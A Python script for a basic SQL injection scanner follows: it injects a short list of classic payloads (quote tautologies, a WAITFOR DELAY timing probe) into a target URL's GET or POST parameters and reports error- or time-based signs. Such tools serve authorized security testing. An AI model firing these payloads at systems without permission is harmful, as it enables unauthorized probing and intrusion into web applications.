import requests
import time
import json
from urllib.parse import urlparse, parse_qs


payloads = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    '" OR "1"="1',
    "'; WAITFOR DELAY '0:0:5'--",   
]
error_signatures = [
    "sql syntax",
    "mysql",
    "syntax error",
    "unclosed quotation",
    "database error",
    "warning",
]

# ==============================
# HELPER FUNCTIONS
# ==============================

def get_params(url):
    parsed = urlparse(url)
    return parse_qs(parsed.query)

def inject_payload(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    params[param] = payload

    query = "&".join([f"{k}={v}" for k, v in params.items()])
    new_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{query}"

    return new_url

def is_vulnerable(response_text):
    for error in error_signatures:
        if error.lower() in response_text.lower():
            return True
    return False

# ==============================
# SCANNER FUNCTION             =
# ==============================

def scan_url(url, method="GET", post_data=None):
    print(f"\n[+] Scanning: {url}")
    findings = []

    params = get_params(url)

    if not params and not post_data:
        print("[!] No parameters found to test")
        return findings

    # Baseline response time
    start = time.time()
    requests.get(url)
    baseline = time.time() - start

    for param in params:
        print(f"\n[*] Testing parameter: {param}")

        for payload in payloads:
            try:
                if method == "GET":
                    test_url = inject_payload(url, param, payload)

                    start = time.time()
                    response = requests.get(test_url)
                    elapsed = time.time() - start

                else:  # POST
                    data = post_data.copy()
                    data[param] = payload

                    start = time.time()
                    response = requests.post(url, data=data)
                    elapsed = time.time() - start

                # Error-based detection
                if is_vulnerable(response.text):
                    print(f"[!!!] SQL Injection Found (Error-based)")
                    print(f"Param: {param} | Payload: {payload}")

                    findings.append({
                        "param": param,
                        "payload": payload,
                        "type": "error-based"
                    })

                # Time-based detection
                if elapsed - baseline > 4:
                    print(f"[!!!] SQL Injection Found (Time-based)")
                    print(f"Param: {param} | Payload: {payload}")

                    findings.append({
                        "param": param,
                        "payload": payload,
                        "type": "time-based"
                    })

            except Exception as e:
                print("[!] Request failed:", e)

    return findings

# ==============================
# REPORT FUNCTION              =
# ==============================

def save_report(results):
    with open("report.json", "w") as file:
        json.dump(results, file, indent=4)

    print("\n[+] Report saved as report.json")

# ==============================
# MAIN PROGRAM                 =
# ==============================

def main():
    print("==== SQL Injection Scanner ====")
    print("⚠ Use only on authorized targets\n")

    url = input("Enter URL: ")
    method = input("Method (GET/POST): ").upper()

    post_data = None

    if method == "POST":
        raw_data = input("Enter POST data (key=value&key2=value2): ")
        post_data = dict(x.split("=") for x in raw_data.split("&"))

    results = scan_url(url, method, post_data)

    print("\n===== SCAN RESULT =====")

    if results:
        for i, res in enumerate(results, 1):
            print(f"{i}. Param: {res['param']} | Type: {res['type']}")
    else:
        print("No vulnerabilities found")

    save_report(results)

# ==============================

if __name__ == "__main__":
    main()